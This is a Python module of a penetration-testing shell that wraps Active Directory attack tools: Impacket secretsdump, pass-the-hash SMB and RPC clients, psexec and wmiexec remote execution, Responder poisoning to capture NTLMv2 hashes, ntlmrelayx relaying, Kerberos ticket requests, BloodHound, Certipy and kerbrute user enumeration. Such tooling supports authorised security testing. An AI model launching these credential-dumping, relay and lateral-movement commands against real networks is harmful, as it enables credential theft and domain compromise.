# SPDX-License-Identifier: AGPL-3.0-only
# Copyright (C) 2024-2026 Mateo Galagorri. Additional terms: NOTICE.md
"""Active Directory module — enum, relay, kerberos attacks, bloodhound, certipy."""

from __future__ import annotations

import os
import ipaddress
import platform
import re
import tempfile
from getpass import getpass
from pathlib import Path
from urllib.parse import urlsplit

import cmd2
from cmd2 import with_default_category

import utils.string_format as sf
from utils.base_shell import BaseShell
from utils.check_var import check_vars
from utils.storage import contained_path, private_directory
from utils.validation import valid_interface

PLATFORM_SYSTEM = platform.system()
_EMPTY_LM_HASH = "aad3b435b51404eeaad3b435b51404ee"
_HOST_LABEL = re.compile(r"[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?")


def _relay_target(value: str) -> str:
    """Validate one explicitly supplied endpoint without expanding its scope."""
    if not value or any(ord(character) < 32 or ord(character) == 127 for character in value):
        raise ValueError("Relay targets must be nonempty single-line endpoints")
    target = value.strip()
    if not target or any(character.isspace() for character in target):
        raise ValueError("Relay targets cannot contain whitespace")
    if "://" in target:
        parsed = urlsplit(target)
        if (parsed.scheme.lower() != "smb" or not parsed.hostname or parsed.username is not None
                or parsed.password is not None or parsed.port is not None
                or parsed.query or parsed.fragment or parsed.path not in {"", "/"}):
            raise ValueError("Relay URL must contain only smb://host")
        host = _relay_target(parsed.hostname)
        if "/" in host and not host.startswith("smb://"):
            raise ValueError("Use bare CIDR notation for an explicit relay network")
        if host.startswith("smb://"):
            return host
        return "smb://" + host
    if "/" in target:
        # strict=True rejects host bits instead of silently broadening to a network.
        return str(ipaddress.ip_network(target, strict=True))
    try:
        address = ipaddress.ip_address(target)
        return f"smb://[{address}]" if address.version == 6 else str(address)
    except ValueError:
        if ":" in target or all(character in "0123456789." for character in target):
            raise ValueError("Invalid relay IP address") from None
    hostname = target.rstrip(".")
    if len(hostname) > 253 or not all(_HOST_LABEL.fullmatch(label) for label in hostname.split(".")):
        raise ValueError("Relay target must be an IP, exact CIDR, hostname, or smb://host")
    return target


def _publish_targets(path: Path, targets: list[str]) -> None:
    """Atomically publish a private snapshot without replacing an existing file."""
    directory = private_directory(path.parent)
    fd, temporary = tempfile.mkstemp(prefix=".relay-targets-", suffix=".tmp", dir=directory)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as stream:
            stream.write("\n".join(targets) + "\n")
            stream.flush()
            os.fsync(stream.fileno())
        # Both names are on the same filesystem. Link creation fails if another
        # invocation already published this destination, unlike os.replace.
        if os.name == "nt":
            # Windows rename fails when the destination already exists.
            os.rename(temporary, path)
        else:
            os.link(temporary, path)
    finally:
        Path(temporary).unlink(missing_ok=True)


def _ntlm_pair(value: str) -> str:
    """Normalise an NT hash or LM:NT pair for tools using NTLM authentication."""
    parts = value.split(":")
    if len(parts) == 1:
        lm_hash, nt_hash = _EMPTY_LM_HASH, parts[0]
    elif len(parts) == 2:
        lm_hash, nt_hash = parts[0] or _EMPTY_LM_HASH, parts[1]
    else:
        raise ValueError("hash must be 32 hexadecimal characters or an LM:NT pair")
    if not all(re.fullmatch(r"[0-9a-fA-F]{32}", part) for part in (lm_hash, nt_hash)):
        raise ValueError("hash must be 32 hexadecimal characters or an LM:NT pair")
    return f"{lm_hash}:{nt_hash}"


@with_default_category("Main commands")
class ADHacking(BaseShell):
    def __init__(self):
        super().__init__("AD-Hacking", "Active Directory attacks & enumeration")
        self.domain = ""
        self.target_path = ""
        self.user = ""
        self.hash = ""
        self.addr = ""
        self.target_name = ""
        self.service = ""
        self.interface = ""
        self.network = ""
        self.dc_ip = ""
        self.wordlist = ""
        self.cert_file = ""
        self.targets_file = f"{self.resultsPath}targets.txt"
        self.targets_input_file = ""
        self.add_settable(cmd2.Settable("domain", str, "Target Domain (example.local)", self))
        self.add_settable(cmd2.Settable("targets_file", str, "New relay snapshot inside this category; existing files are never overwritten", self))
        self.add_settable(cmd2.Settable("targets_input_file", str, "Optional existing relay targets list (read only)", self, completer=cmd2.Cmd.path_complete))
        self.add_settable(cmd2.Settable("network", str, "Target network (192.168.1.0/24)", self))
        self.add_settable(cmd2.Settable("interface", str, "Local interface (eth0)", self))
        self.add_settable(cmd2.Settable("service", str, "Target service name", self))
        self.add_settable(cmd2.Settable("target_name", str, "Target hostname (WS-01)", self))
        self.add_settable(cmd2.Settable("target_path", str, "Format: //IP/DIR", self))
        self.add_settable(cmd2.Settable("addr", str, "Target IP Address", self))
        self.add_settable(cmd2.Settable("user", str, "Domain Username", self))
        self.add_settable(cmd2.Settable("hash", str, "NTLM Hash", self))
        self.add_settable(cmd2.Settable("dc_ip", str, "Domain Controller IP", self))
        self.add_settable(cmd2.Settable("wordlist", str, "Kerbrute usernames file", self, completer=cmd2.Cmd.path_complete))
        self.add_settable(cmd2.Settable("cert_file", str, "Certipy PFX certificate path", self, completer=cmd2.Cmd.path_complete))
        self.do_help("-v")

    def _hash_pair(self):
        try:
            return _ntlm_pair(self.hash)
        except ValueError as exc:
            print(sf.fail(str(exc)))
            return None

    def _auth_args(self, hash_flag="-hashes"):
        """Prompt before launch: detached tools cannot read a password from stdin."""
        if self.hash:
            pair = self._hash_pair()
            return [hash_flag, pair] if pair else None
        password = getpass("Password: ")
        if not password:
            print(sf.fail("A password or hash is required."))
            return None
        return ["-p", password]

    # ── Impacket classic ──────────────────────────────────────────────

    def do_secrets_dump_hashfile(self, arg):
        "Impacket secretsdump from hash"
        target = self.target_name or self.addr or self.dc_ip
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user},
                       {"name": "hash", "value": self.hash}, {"name": "target_name/addr/dc_ip", "value": target}]):
            hashes = self._hash_pair()
            if not hashes:
                return
            self.run(["impacket-secretsdump", f"{self.domain}/{self.user}@{target}", "-hashes", hashes])

    def do_secrets_dump_kerberos(self, arg):
        "Impacket secretsdump with TGT"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "target_name", "value": self.target_name}]):
            self.run(["impacket-secretsdump", f"{self.domain}/{self.user}@{self.target_name}", "-k", "-no-pass"])

    def do_pth_smb(self, arg):
        "Pass-the-Hash SMB client"
        if check_vars([{"name": "target_path", "value": self.target_path}, {"name": "user", "value": self.user}, {"name": "hash", "value": self.hash}, {"name": "domain", "value": self.domain}]):
            pair = self._hash_pair()
            if pair:
                self.run(["pth-smbclient", self.target_path, "-U", self.user, "--pw-nt-hash", pair.split(":")[1], "-W", self.domain])

    def do_pth_rpc(self, arg):
        "Pass-the-Hash RPC client"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "hash", "value": self.hash}, {"name": "addr", "value": self.addr}]):
            pair = self._hash_pair()
            if pair:
                self.run(["pth-rpcclient", "-U", f"{self.domain}/{self.user}%{pair}", f"//{self.addr}"])

    def do_get_tgt(self, arg):
        "Impacket getTGT (NTLM hash → TGT)"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "hash", "value": self.hash}]):
            pair = self._hash_pair()
            if pair:
                self.run(["impacket-getTGT", f"{self.domain}/{self.user}", "-hashes", pair], cwd=self.results_dir)

    def do_get_st(self, arg):
        "Impacket getST (service ticket)"
        if check_vars([{"name": "service", "value": self.service}, {"name": "target_name", "value": self.target_name}, {"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}]):
            self.run(["impacket-getST", "-spn", f"{self.service}/{self.target_name}", "-no-pass", "-k", f"{self.domain}/{self.user}"], cwd=self.results_dir)

    def do_ps_exec(self, arg):
        "Impacket PsExec with Kerberos"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "target_name", "value": self.target_name}]):
            self.run(["impacket-psexec", f"{self.domain}/{self.user}@{self.target_name}", "-k", "-no-pass"])

    def do_wmiexec(self, arg):
        "Impacket wmiexec"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "addr", "value": self.addr}]):
            credentials = self._auth_args()
            if credentials is None:
                return
            # Impacket takes cleartext credentials in its target syntax, not -p.
            if credentials[0] == "-p":
                target = f"{self.domain}/{self.user}:{credentials[1]}@{self.addr}"
                credentials = []
            else:
                target = f"{self.domain}/{self.user}@{self.addr}"
            self.run(["impacket-wmiexec", target, *credentials])

    # ── Responder / Relay ─────────────────────────────────────────────

    def do_get_ntlmv2_hash(self, arg):
        "LLMNR/NBTNS responder to capture NTLMv2"
        if check_vars([{"name": "interface", "value": self.interface}]):
            self.run(["responder", "-I", self.interface, "-Pv"])

    def do_responder_analyze(self, arg):
        "Responder in analyze mode (no poisoning)"
        if check_vars([{"name": "interface", "value": self.interface}]):
            self.run(["responder", "-I", self.interface, "-A"])

    def do_ntlmsmb_relay(self, arg):
        "NTLM->SMB relay: validate explicit targets and create a new private snapshot"
        if check_vars([{"name": "network", "value": self.network}, {"name": "interface", "value": self.interface}]):
            try:
                if not valid_interface(self.interface):
                    raise ValueError("Set a valid local interface name")
                network = str(ipaddress.ip_network(self.network, strict=True))
                directory = private_directory(self.results_dir)
                selected = Path(self.targets_file).expanduser()
                destination = contained_path(selected if selected.is_absolute() else directory / selected, directory)
                if destination.exists():
                    raise ValueError("Relay snapshot already exists; set targets_file to a new filename inside the category")
                targets = []
                if self.targets_input_file:
                    source = Path(self.targets_input_file).expanduser().resolve(strict=True)
                    if not source.is_file() or source.stat().st_size > 1024 * 1024:
                        raise ValueError("targets_input_file must be a regular file of at most 1 MiB")
                    targets = [_relay_target(line) for line in source.read_text(encoding="utf-8").splitlines()]
                else:
                    while True:
                        targets.append(_relay_target(input("Explicit relay IP/CIDR/hostname or smb://host: ")))
                        if input("Stop? [y/n]: ").strip().lower() == "y":
                            break
                if not targets:
                    raise ValueError("Provide at least one explicit relay target")
                _publish_targets(destination, list(dict.fromkeys(targets)))
            except (OSError, ValueError) as exc:
                message = str(exc) if isinstance(exc, ValueError) else "Could not read/write relay targets; check paths and permissions"
                print(sf.fail(message))
                return
            self.run(["crackmapexec", "smb", network])
            self.run(["impacket-ntlmrelayx", "-smb2support", "-tf", str(destination), "-socks"], cwd=self.results_dir)
            self.run(["responder", "-I", self.interface, "-Pv"])

    # ── BloodHound ────────────────────────────────────────────────────

    def do_bloodhound(self, arg):
        "Run bloodhound-ce-python; load its zip in BloodHound CE"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}]):
            credentials = self._auth_args("--hashes")
            if credentials is None:
                return
            extra = ["-c", "All", *credentials]
            if self.target_name or self.dc_ip:
                extra.extend(["-dc", self.target_name or self.dc_ip])
            if self.dc_ip or self.addr:
                extra.extend(["-ns", self.dc_ip or self.addr])
            self.run([
                "bloodhound-ce-python", "-d", self.domain,
                "-u", self.user,
                *extra, "--zip",
            ], self.resultsPath, cwd=self.results_dir)

    # ── Certipy (AD CS) ───────────────────────────────────────────────

    def do_certipy_find(self, arg):
        "Certipy — enumerate AD CS"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}]):
            extra = self._auth_args()
            if extra is None:
                return
            if self.dc_ip or self.addr:
                extra.extend(["-dc-ip", self.dc_ip or self.addr])
            self.run(["certipy-ad", "find", "-u", f"{self.user}@{self.domain}", *extra], self.resultsPath, cwd=self.results_dir)

    def do_certipy_auth(self, arg):
        "Certipy — authenticate using cert_file (PFX certificate)"
        if check_vars([{"name": "cert_file", "value": self.cert_file}]):
            try:
                certificate = Path(self.cert_file).expanduser().resolve(strict=True)
                if not certificate.is_file():
                    raise ValueError
            except (OSError, ValueError):
                print(sf.fail("cert_file must name an existing PFX file"))
                return
            extra = []
            if self.domain:
                extra.extend(["-domain", self.domain])
            if self.user:
                extra.extend(["-username", self.user])
            if self.dc_ip or self.addr:
                extra.extend(["-dc-ip", self.dc_ip or self.addr])
            self.run(["certipy-ad", "auth", "-pfx", str(certificate), *extra], self.resultsPath, cwd=self.results_dir)

    # ── LDAP / DNS / enum ─────────────────────────────────────────────

    def do_ldapdomaindump(self, arg):
        "LDAP domain dump"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}]):
            extra = self._auth_args("-p")
            if extra is None:
                return
            self.run(["ldapdomaindump", f"ldap://{self.dc_ip or self.addr or self.domain}", "-u", f"{self.domain}\\{self.user}", *extra, "-o", self.resultsPath], self.resultsPath)

    def do_adidnsdump(self, arg):
        "ADIDNS dump (DNS records from AD)"
        if check_vars([{"name": "domain", "value": self.domain}, {"name": "user", "value": self.user}, {"name": "dc_ip", "value": self.dc_ip}]):
            extra = self._auth_args("-p")
            if extra is None:
                return
            self.run(["adidnsdump", "-u", f"{self.domain}\\{self.user}", *extra, self.dc_ip], self.resultsPath, cwd=self.results_dir)

    def do_crackmapexec_smb(self, arg):
        "crackmapexec SMB sweep"
        if check_vars([{"name": "network", "value": self.network}]):
            extra = []
            if self.user:
                extra.extend(["-u", self.user])
            if self.hash:
                pair = self._hash_pair()
                if not pair:
                    return
                extra.extend(["-H", pair])
            self.run(["crackmapexec", "smb", self.network, *extra])

    def do_enum4linux(self, arg):
        "enum4linux-ng SMB enumeration"
        if check_vars([{"name": "addr", "value": self.addr}]):
            self.run(["enum4linux-ng", "-A", self.addr], self.resultsPath)

    def do_smbclient(self, arg):
        "SMB client list shares"
        if check_vars([{"name": "addr", "value": self.addr}]):
            self.run(["smbclient", "-L", f"//{self.addr}", "-N"])

    # ── Kerberos ──────────────────────────────────────────────────────

    def do_kerbrute_userenum(self, arg):
        "Kerbrute user enumeration"
        if check_vars([{"name": "domain", "value": self.domain}]):
            wl = self.wordlist or input("Wordlist path [/usr/share/wordlists/names.txt]: ").strip() or "/usr/share/wordlists/names.txt"
            controller = ["--dc", self.dc_ip or self.addr] if self.dc_ip or self.addr else []
            self.run(["kerbrute", "userenum", "-d", self.domain, *controller, wl], self.resultsPath)


def main():
    ADHacking().cmdloop()
